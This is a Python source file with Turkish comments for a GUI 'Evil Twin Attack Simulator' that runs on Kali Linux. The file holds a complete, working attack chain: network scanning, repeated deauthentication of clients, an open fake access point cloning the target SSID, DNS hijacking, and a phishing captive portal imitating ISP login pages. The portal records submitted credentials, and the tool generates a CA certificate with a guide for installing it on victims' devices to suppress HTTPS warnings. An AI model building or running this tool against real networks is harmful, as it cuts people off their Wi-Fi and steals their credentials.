#!/usr/bin/env python3
"""
Evil Twin Attack Simulator - Kali Linux
Gereksinimler: aircrack-ng, hostapd, dnsmasq, python3-tk
Kurulum: sudo apt install aircrack-ng hostapd dnsmasq python3-tk -y
Çalıştırma: sudo python3 evil_twin_tool.py
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import os
import subprocess
import threading
import time
import http.server
import ssl
import shutil
import tempfile

import portals

CERT_DIR = os.path.join(tempfile.gettempdir(), "crypton_et_certs")

# Sertifikada yer alacak alan adları (tüm portal domainleri + gateway IP)
CERT_DOMAINS = list(portals.PORTAL_DOMAINS.values()) + ["10.0.0.1", "localhost"]


def find_openssl():
    p = shutil.which("openssl")
    if p:
        return p
    # Windows'ta Git ile gelen openssl yolları
    for c in (r"C:\Program Files\Git\usr\bin\openssl.exe",
              r"C:\Program Files (x86)\Git\usr\bin\openssl.exe",
              os.path.expandvars(r"%LOCALAPPDATA%\Programs\Git\usr\bin\openssl.exe")):
        if os.path.exists(c):
            return c
    return None


def ensure_certs(log=None):
    """CA + sunucu sertifikasını üretir (varsa yeniden üretmez).
    Dönüş: (server_crt, server_key, ca_crt) veya None."""
    crt = os.path.join(CERT_DIR, "server.crt")
    key = os.path.join(CERT_DIR, "server.key")
    ca = os.path.join(CERT_DIR, "ca.crt")
    if os.path.exists(crt) and os.path.exists(key) and os.path.exists(ca):
        return crt, key, ca
    openssl = find_openssl()
    if not openssl:
        if log:
            log("⚠ openssl bulunamadı - HTTPS devre dışı, HTTP kullanılacak.")
        return None
    os.makedirs(CERT_DIR, exist_ok=True)
    san = ",".join(f"DNS:{d}" if not d.replace(".", "").isdigit()
                   else f"IP:{d}" for d in CERT_DOMAINS)
    san_file = os.path.join(CERT_DIR, "san.cnf")
    with open(san_file, "w") as f:
        f.write(f"[req]\ndistinguished_name=dn\n[dn]\n[v3]\nsubjectAltName={san}\n")
    cmds = [
        f'"{openssl}" req -x509 -newkey rsa:2048 -nodes -keyout "{CERT_DIR}/ca.key" '
        f'-out "{ca}" -days 3650 -subj "/CN=Crypton Evil Twin CA"',
        f'"{openssl}" req -newkey rsa:2048 -nodes -keyout "{key}" '
        f'-out "{CERT_DIR}/server.csr" -subj "/CN={CERT_DOMAINS[0]}"',
        f'"{openssl}" x509 -req -in "{CERT_DIR}/server.csr" -CA "{ca}" '
        f'-CAkey "{CERT_DIR}/ca.key" -CAcreateserial -out "{crt}" '
        f'-days 3650 -extfile "{san_file}" -extensions v3',
    ]
    for c in cmds:
        r = subprocess.run(c, shell=True, capture_output=True, text=True,
                           encoding="utf-8", errors="replace")
        if r.returncode != 0:
            if log:
                log(f"⚠ Sertifika komutu hata verdi: {r.stderr[:200]}")
            return None
    if log:
        log(f"🔐 Sertifikalar üretildi: {CERT_DIR}")
    return crt, key, ca

CREDS_FILE = "/tmp/evil_twin_creds.txt"

ASCII_CRYPTON = r"""
  ____ ____ ____ ____ ____ ____ ____ 
 ||C |||R |||Y |||P |||T |||O |||N ||
 ||__|||__|||__|||__|||__|||__|||__||
 |/__\|/__\|/__\|/__\|/__\|/__\|/__\|
"""

# Animasyon için yeşil tonları
GREEN_SHADES = ["#00ff41", "#39ff14", "#00c853", "#a8ff60", "#00e676", "#7CFC00"]


class EvilTwinTool:
    def __init__(self, root):
        self.root = root
        self.root.title("Evil Twin Attack Simulator")
        self.root.geometry("880x760")
        self.root.configure(bg="#1e1e2e")

        self.running = False
        self.monitor_iface = None
        self.ap_iface = "wlan0ap"
        self.procs = []

        self.setup_ui()

    # ---------------- ASCII Banner -----------------
    def build_banner(self):
        self.banner_lines = [ln for ln in ASCII_CRYPTON.splitlines() if ln.strip()]
        self.banner_label = tk.Label(self.root, text="", justify="left",
                                     font=("Courier New", 12, "bold"),
                                     fg=GREEN_SHADES[0], bg="#1e1e2e")
        self.banner_label.pack(pady=(10, 0))

        # Yazı makinesi efekti: satırlar tek tek harf harf çıkar
        self._banner_reveal = 0          # toplam görünür harf sayısı
        self._banner_text = "\n".join(self.banner_lines)
        self._reveal_done = False
        self._color_idx = 0
        self._animate_banner()

    def _animate_banner(self):
        if not self._reveal_done:
            # Harfleri sırayla göster (typewriter)
            self._banner_reveal += 4
            shown = self._banner_text[:self._banner_reveal]
            self.banner_label.configure(text=shown, fg=GREEN_SHADES[0])
            if self._banner_reveal >= len(self._banner_text):
                self._reveal_done = True
            self.root.after(40, self._animate_banner)
        else:
            # Yazı tamamen görününce yeşil tonları arasında yanıp söner
            self._color_idx = (self._color_idx + 1) % len(GREEN_SHADES)
            self.banner_label.configure(fg=GREEN_SHADES[self._color_idx])
            self.root.after(600, self._animate_banner)

    # ---------------- UI -----------------
    def setup_ui(self):
        style = ttk.Style()
        style.theme_use("clam")
        style.configure("TNotebook", background="#1e1e2e", borderwidth=0)
        style.configure("TFrame", background="#1e1e2e")
        style.configure("TLabel", background="#1e1e2e", foreground="#cdd6f4",
                        font=("DejaVu Sans", 10))
        style.configure("TButton", font=("DejaVu Sans", 10, "bold"))
        style.configure("Header.TLabel", font=("DejaVu Sans", 14, "bold"),
                        foreground="#89b4fa")
        style.map("TButton", background=[("active", "#74c7ec")],
                  foreground=[("active", "#11111b")])
        style.configure("TButton", background="#89b4fa", foreground="#11111b")

        self.build_banner()
        ttk.Label(self.root, text="😈 Evil Twin Attack Simulator",
                  style="Header.TLabel").pack(pady=4)

        nb = ttk.Notebook(self.root)
        nb.pack(fill="both", expand=True, padx=10, pady=5)

        tab_attack = ttk.Frame(nb)
        tab_log = ttk.Frame(nb)
        tab_creds = ttk.Frame(nb)
        nb.add(tab_attack, text=" Saldırı ")
        nb.add(tab_log, text=" Loglar ")
        nb.add(tab_creds, text=" Yakalanan Bilgiler ")

        self.build_attack_tab(tab_attack)
        self.build_log_tab(tab_log)
        self.build_creds_tab(tab_creds)

    def build_attack_tab(self, f):
        rows = [
            ("Kablosuz Arayüz (örn: wlan0):", "wlan0", "iface"),
            ("Hedef Ağ Adı (SSID):", "", "ssid"),
            ("Hedef BSSID (boş = broadcast):", "", "bssid"),
            ("Kanal (örn: 6):", "6", "channel"),
            ("Deauth Paket Aralığı (sn):", "10", "deauth"),
        ]
        self.entries = {}
        for i, (label, default, key) in enumerate(rows):
            ttk.Label(f, text=label).grid(row=i, column=0, sticky="w", padx=10, pady=4)
            e = ttk.Entry(f, width=30)
            e.insert(0, default)
            e.grid(row=i, column=1, pady=4, sticky="w")
            self.entries[key] = e

        ttk.Label(f, text="Fake Portal Şablonu:").grid(row=5, column=0, sticky="w", padx=10, pady=4)
        self.portal_var = tk.StringVar(value="turk_telekom")
        cb = ttk.Combobox(f, textvariable=self.portal_var, state="readonly", width=27,
                          values=[portals.TEMPLATE_LABELS[k] for k in portals.TEMPLATE_ORDER])
        cb.grid(row=5, column=1, pady=4, sticky="w")

        btns = ttk.Frame(f)
        btns.grid(row=6, column=0, columnspan=2, pady=12)
        self.scan_btn = ttk.Button(btns, text="🔍 Ağları Tara", command=self.scan_networks)
        self.scan_btn.grid(row=0, column=0, padx=5)
        self.start_btn = ttk.Button(btns, text="▶ Saldırıyı Başlat", command=self.start_attack)
        self.start_btn.grid(row=0, column=1, padx=5)
        self.stop_btn = ttk.Button(btns, text="⏹ Durdur", command=self.stop_attack, state="disabled")
        self.stop_btn.grid(row=0, column=2, padx=5)

        ttk.Label(f, text="Tespit Edilen Ağlar (çift tıkla → seç):").grid(
            row=7, column=0, sticky="w", padx=10)
        cols = ("SSID", "BSSID", "Kanal", "Güç")
        self.scan_tree = ttk.Treeview(f, columns=cols, show="headings", height=7)
        for c, w in zip(cols, (200, 180, 70, 70)):
            self.scan_tree.heading(c, text=c)
            self.scan_tree.column(c, width=w, anchor="w")
        self.scan_tree.grid(row=8, column=0, columnspan=2, padx=10, pady=5, sticky="nsew")
        self.scan_tree.bind("<Double-1>", self.on_scan_select)

        f.columnconfigure(1, weight=1)
        f.rowconfigure(8, weight=1)

    def build_log_tab(self, f):
        self.log_box = scrolledtext.ScrolledText(f, bg="#313244", fg="#a6e3a1",
                                                 font=("Monospace", 10), state="disabled")
        self.log_box.pack(fill="both", expand=True, padx=10, pady=10)

    def build_creds_tab(self, f):
        self.creds_box = scrolledtext.ScrolledText(f, bg="#313244", fg="#f9e2af",
                                                   font=("Monospace", 10), state="disabled")
        self.creds_box.pack(fill="both", expand=True, padx=10, pady=10)
        ttk.Button(f, text="Kayıtları Temizle", command=self.clear_creds).pack(pady=5)

    def on_scan_select(self, event):
        sel = self.scan_tree.selection()
        if not sel:
            return
        ssid, bssid, ch, _ = self.scan_tree.item(sel[0], "values")
        self.entries["ssid"].delete(0, "end"); self.entries["ssid"].insert(0, ssid)
        self.entries["bssid"].delete(0, "end"); self.entries["bssid"].insert(0, bssid)
        self.entries["channel"].delete(0, "end"); self.entries["channel"].insert(0, ch)

    # ---------------- Yardımcılar -----------------
    def check_dependencies(self):
        """Gerekli Linux araçlarının kurulu olup olmadığını kontrol eder."""
        missing = []
        for tool in ("airmon-ng", "airodump-ng", "aireplay-ng", "hostapd", "dnsmasq", "iw"):
            r = self.run_cmd(f"command -v {tool}")
            if r is None or r.returncode != 0:
                missing.append(tool)
        return missing
    def log(self, msg):
        def _append():
            self.log_box.configure(state="normal")
            self.log_box.insert("end", f"[{time.strftime('%H:%M:%S')}] {msg}\n")
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
        self.root.after(0, _append)

    def run_cmd(self, cmd, bg=False):
        try:
            if bg:
                return subprocess.Popen(cmd, shell=True,
                                        stdout=subprocess.DEVNULL,
                                        stderr=subprocess.DEVNULL)
            return subprocess.run(cmd, shell=True, capture_output=True, text=True,
                                  encoding="utf-8", errors="replace")
        except Exception as e:
            self.log(f"Komut hatası: {cmd} -> {e}")
            return None

    # ---------------- Tarama -----------------
    def scan_networks(self):
        iface = self.entries["iface"].get().strip()
        if not iface:
            messagebox.showerror("Hata", "Arayüz adı girin!")
            return
        missing = self.check_dependencies()
        if missing:
            messagebox.showerror(
                "Eksik Araçlar",
                "Tarama Kali Linux gerektirir. Eksik araçlar:\n"
                + ", ".join(missing)
                + "\n\nBu aracı Kali Linux'ta çalıştırın:\n"
                "sudo apt install aircrack-ng hostapd dnsmasq -y")
            self.log(f"⚠ Eksik araçlar: {', '.join(missing)} — tarama başlatılamadı.")
            return
        self.scan_btn.configure(state="disabled")
        threading.Thread(target=self._scan_worker, args=(iface,), daemon=True).start()

    def _scan_worker(self, iface):
        mon = f"{iface}mon"
        self.log(f"Tarama başlıyor ({iface})...")
        self.run_cmd("sudo airmon-ng check kill")
        self.run_cmd(f"sudo airmon-ng start {iface}")

        self.run_cmd(f"sudo timeout 12 airodump-ng {mon} -w /tmp/et_scan --output-format csv")

        aps = []
        try:
            with open("/tmp/et_scan-01.csv") as fh:
                lines = fh.read().splitlines()
            for line in lines:
                line = line.strip()
                if not line or "Station" in line:
                    if aps:
                        break
                    continue
                parts = [p.strip() for p in line.split(",")]
                if len(parts) > 13 and parts[0] and parts[0] != "BSSID" and parts[13]:
                    aps.append((parts[13], parts[0], parts[3], parts[8]))
        except FileNotFoundError:
            self.log("Tarama dosyası oluşmadı (sürücü/izın sorunu olabilir).")

        self.root.after(0, lambda: self._update_scan_table(aps))

        self.run_cmd(f"sudo airmon-ng stop {mon} 2>/dev/null")
        self.run_cmd("sudo service NetworkManager restart")
        self.log("Tarama bitti, arayüz yönetim moduna döndürüldü.")

    def _update_scan_table(self, aps):
        for i in self.scan_tree.get_children():
            self.scan_tree.delete(i)
        for ap in aps:
            self.scan_tree.insert("", "end", values=ap)
        self.log(f"{len(aps)} ağ bulundu.")
        self.scan_btn.configure(state="normal")

    # ---------------- Saldırı -----------------
    def start_attack(self):
        vals = {k: e.get().strip() for k, e in self.entries.items()}
        if not vals["iface"] or not vals["ssid"] or not vals["channel"]:
            messagebox.showerror("Hata", "Arayüz, SSID ve Kanal zorunlu!")
            return
        missing = self.check_dependencies()
        if missing:
            messagebox.showerror(
                "Eksik Araçlar",
                "Saldırı Kali Linux gerektirir. Eksik araçlar:\n"
                + ", ".join(missing))
            return
        self.running = True
        self.start_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        threading.Thread(target=self._attack_worker, args=(vals,), daemon=True).start()

    def _attack_worker(self, v):
        try:
            self.log("=== SALDIRI BAŞLIYOR ===")
            iface = v["iface"]
            self.monitor_iface = f"{iface}mon"

            # 1) Monitor mode
            self.log("[1/5] Monitor moduna geçiliyor...")
            self.run_cmd("sudo airmon-ng check kill")
            self.run_cmd(f"sudo airmon-ng start {iface}")

            # 2) Deauth döngüsü
            bssid = v["bssid"] if v["bssid"] else "FF:FF:FF:FF:FF:FF"
            self.log(f"[2/5] Deauth attack başlıyor (hedef: {bssid})...")
            self._start_deauth(bssid)

            # 3) Sanal AP arayüzü + hostapd
            self.log("[3/5] Sahte AP kuruluyor...")
            self.run_cmd(f"sudo iw dev {self.monitor_iface} interface add {self.ap_iface} type managed 2>/dev/null")
            hostapd_conf = f"""interface={self.ap_iface}
driver=nl80211
ssid={v['ssid']}
channel={v['channel']}
hw_mode=g
auth_algs=1
wpa=0
"""
            with open("/tmp/hostapd.conf", "w") as f:
                f.write(hostapd_conf)
            self.procs.append(self.run_cmd("sudo hostapd /tmp/hostapd.conf", bg=True))

            # 4) DHCP/DNS
            self.log("[4/5] DHCP/DNS (dnsmasq) başlatılıyor...")
            dnsmasq_conf = f"""interface={self.ap_iface}
dhcp-range=10.0.0.10,10.0.0.100,12h
address=/#/10.0.0.1
no-resolv
bind-interfaces
"""
            with open("/tmp/dnsmasq.conf", "w") as f:
                f.write(dnsmasq_conf)
            self.run_cmd(f"sudo ip addr add 10.0.0.1/24 dev {self.ap_iface} 2>/dev/null")
            self.run_cmd(f"sudo ip link set {self.ap_iface} up")
            self.procs.append(self.run_cmd("sudo dnsmasq -C /tmp/dnsmasq.conf -d", bg=True))

            # 5) Captive portal
            self.log("[5/5] Fake portal başlatılıyor...")
            threading.Thread(target=self._run_portal, daemon=True).start()

            self.log("✅ Saldırı aktif! İstemciler deauth edilip sahte ağa düşecek.")

            # Deauth'u sürekli tut
            while self.running:
                time.sleep(5)

        except Exception as e:
            self.log(f"❌ Hata: {e}")
            self.running = False

    def _start_deauth(self, bssid):
        deauth_interval = self.entries["deauth"].get().strip() or "10"
        cmd = (f"sudo timeout {deauth_interval} aireplay-ng --deauth 0 "
               f"-a {bssid} {self.monitor_iface}")
        p = self.run_cmd(cmd, bg=True)
        self.procs.append(p)

        def _loop():
            while self.running:
                time.sleep(int(deauth_interval))
                if self.running:
                    self.procs.append(self.run_cmd(cmd, bg=True))
        threading.Thread(target=_loop, daemon=True).start()

    # ---------------- Fake Portal -----------------
    def _run_portal(self):
        label = self.portal_var.get()
        label_to_key = {v: k for k, v in portals.TEMPLATE_LABELS.items()}
        template = label_to_key.get(label, label)
        html = portals.get_portal_html(template)
        domain = portals.get_portal_domain(template)

        certs = ensure_certs(log=self.log)
        if certs:
            server_crt, server_key, ca_crt = certs
            ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ssl_ctx.load_cert_chain(server_crt, server_key)
            self.log(f"🌐 Portal: https://{domain}/ (HTTPS aktif)")
            self.log(f"📜 Kurban cihazına CA kurulursa uyarı görünmez: "
                     f"{ca_crt}")
        else:
            ssl_ctx = None
            self.log(f"🌐 Portal: http://{domain}/ (HTTP)")

        class PortalHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                host = (self.headers.get("Host") or "").split(":")[0]
                # Sertifika kurulum rehberi (her Host'tan erişilebilir)
                if self.path == "/cert-setup":
                    guide = portals.cert_guide_html(domain)
                    self.send_response(200)
                    self.send_header("Content-type", "text/html; charset=utf-8")
                    self.end_headers()
                    self.wfile.write(guide.encode())
                    return
                # CA sertifikası indirme yolu
                if self.path == "/ca.crt":
                    if certs:
                        try:
                            with open(certs[2], "rb") as f:
                                data = f.read()
                            self.send_response(200)
                            self.send_header("Content-type",
                                             "application/x-x509-ca-cert")
                            self.end_headers()
                            self.wfile.write(data)
                        except Exception:
                            self.send_error(404)
                    else:
                        self.send_error(404)
                    return
                # HTTPS sunucusunda direkt portal göster
                if ssl_ctx:
                    if host != domain:
                        self.send_response(302)
                        self.send_header("Location", f"https://{domain}/")
                        self.end_headers()
                        return
                    self.send_response(200)
                    self.send_header("Content-type", "text/html; charset=utf-8")
                    self.end_headers()
                    self.wfile.write(html.encode())
                    return
                # HTTP modu: alan adına yönlendir
                if host != domain:
                    self.send_response(302)
                    self.send_header("Location", f"http://{domain}/")
                    self.end_headers()
                    return
                self.send_response(200)
                self.send_header("Content-type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(html.encode())

            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                body = self.rfile.read(length).decode(errors="replace")
                creds = (f"=== YAKALANDI ===\n{body}\n"
                         f"Zaman: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                         + "-" * 40)
                self.root.after(0, lambda: self._save_cred(creds))
                self.send_response(200)
                self.send_header("Content-type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write("<h1>Bağlantınız onaylandı. Wi-Fi'a bağlanabilirsiniz.</h1>".encode())

            def log_message(self, *a):
                pass

        try:
            if certs:
                https_server = http.server.HTTPServer(("0.0.0.0", 443),
                                                      PortalHandler)
                https_server.socket = ssl_ctx.wrap_socket(https_server.socket,
                                                          server_side=True)
                threading.Thread(target=https_server.serve_forever,
                                 daemon=True).start()
            http_server = http.server.HTTPServer(("0.0.0.0", 80), PortalHandler)
            http_server.serve_forever()
        except Exception as e:
            self.log(f"Portal hatası (port 80/443 meşgul olabilir): {e}")

    def _get_portal_html(self, template):
        # Combobox'ta etiket seçilir; etiket -> şablon anahtarı çevirisi yapılır
        label_to_key = {v: k for k, v in portals.TEMPLATE_LABELS.items()}
        template = label_to_key.get(template, template)
        return portals.get_portal_html(template)

    def _save_cred(self, text):
        self.creds_box.configure(state="normal")
        self.creds_box.insert("end", text + "\n")
        self.creds_box.see("end")
        self.creds_box.configure(state="disabled")
        try:
            with open(CREDS_FILE, "a") as f:
                f.write(text + "\n")
        except Exception:
            pass

    def clear_creds(self):
        self.creds_box.configure(state="normal")
        self.creds_box.delete("1.0", "end")
        self.creds_box.configure(state="disabled")

    # ---------------- Durdur / Temizlik -----------------
    def stop_attack(self):
        self.running = False
        self.log("Saldırı durduruluyor, temizlik yapılıyor...")
        self.run_cmd("sudo pkill hostapd")
        self.run_cmd("sudo pkill dnsmasq")
        self.run_cmd("sudo pkill -f aireplay-ng")
        for p in self.procs:
            try:
                p.terminate()
            except Exception:
                pass
        self.procs.clear()
        self.run_cmd(f"sudo ip link set {self.ap_iface} down 2>/dev/null")
        self.run_cmd(f"sudo iw dev {self.ap_iface} del 2>/dev/null")
        if self.monitor_iface:
            self.run_cmd(f"sudo airmon-ng stop {self.monitor_iface} 2>/dev/null")
        self.run_cmd("sudo service NetworkManager restart")
        self.start_btn.configure(state="normal")
        self.stop_btn.configure(state="disabled")
        self.log("✅ Temizlendi. Arayüz eski haline döndü.")


if __name__ == "__main__":
    root = tk.Tk()
    app = EvilTwinTool(root)
    root.mainloop()
